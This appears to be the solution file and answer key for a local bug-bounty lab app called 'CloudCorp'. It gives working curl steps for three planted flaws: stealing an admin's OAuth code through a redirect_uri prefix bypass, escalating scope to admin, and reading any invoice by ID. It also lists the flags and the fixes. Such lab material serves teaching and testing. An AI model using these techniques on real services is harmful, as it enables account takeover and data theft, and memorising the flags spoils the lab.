# CloudCorp — Solution

> Locked until every bug is found (or you give up). Unlock with
> `bountylab solution cloudcorp`.

Start with `bountylab start cloudcorp` and open `http://127.0.0.1:18092`.
Sign in as `alice@test.local / Alice#2026` (`/login`).

```powershell
curl.exe -s -c cc.txt -o NUL -X POST http://127.0.0.1:18092/login -d "email=alice@test.local&password=Alice%232026"
```

---

## 1. `redirect-uri-prefix` (critical, CWE-601, 500 points)

**Root cause:** `redirect_uri.startsWith('http://127.0.0.1:18092/callback')`.
`http://127.0.0.1:18092/callback/../attacker.html` passes, and the browser
normalizes it to `/attacker.html` - so the admin's code lands on the
attacker page.

1. Report this URL to the admin bot (`POST /api/report`):

```
http://127.0.0.1:18092/oauth/authorize?client_id=web&response_type=code&scope=read&redirect_uri=http://127.0.0.1:18092/callback/../attacker.html
```

2. The attacker page captures the admin's code:

```powershell
curl.exe -s http://127.0.0.1:18092/api/captured
```

3. Exchange the code (the token endpoint needs no client secret):

```powershell
curl.exe -s -X POST http://127.0.0.1:18092/oauth/token -d "code=<captured code>"
```

4. Use the admin token:

```powershell
curl.exe -s http://127.0.0.1:18092/api/admin/flag -H "Authorization: Bearer <access_token>"
```

```
FLAG{oauth_r3d1r3ct_ur1_pr3f1x_byp4ss}
```

**Fix:** compare the full URL exactly (no prefix), and bind codes to the
client + redirect_uri, plus require client authentication.

---

## 2. `scope-escalation` (critical, CWE-269, 400 points)

**Root cause:** the `scope` query parameter is stored on the code and token
without validation, and `/api/admin/billing` trusts the token's scope.

```powershell
$location = curl.exe -s -i -b cc.txt "http://127.0.0.1:18092/oauth/authorize?client_id=web&response_type=code&scope=admin&redirect_uri=http://127.0.0.1:18092/callback" | Select-String -Pattern "^location:" | ForEach-Object { $_.Line.Trim() }
# extract code=... from the location, then:
curl.exe -s -X POST http://127.0.0.1:18092/oauth/token -d "code=<code>"
curl.exe -s http://127.0.0.1:18092/api/admin/billing -H "Authorization: Bearer <token>"
```

```
FLAG{sc0p3_3sc4l4t10n_t0_4dm1n}
```

**Fix:** allow-list scopes and check the user's real permissions server-side.

---

## 3. `invoice-idor` (high, CWE-639, 300 points)

**Root cause:** `/api/invoices/:id` returns any invoice to any bearer.

```powershell
curl.exe -s http://127.0.0.1:18092/api/invoices/2 -H "Authorization: Bearer <any token>"
```

```
FLAG{1nv01c3_1d0r_4g41n}
```

**Fix:** check the invoice owner against the token subject.

---

## Flags

Submit each with `bountylab submit cloudcorp <flag>`.
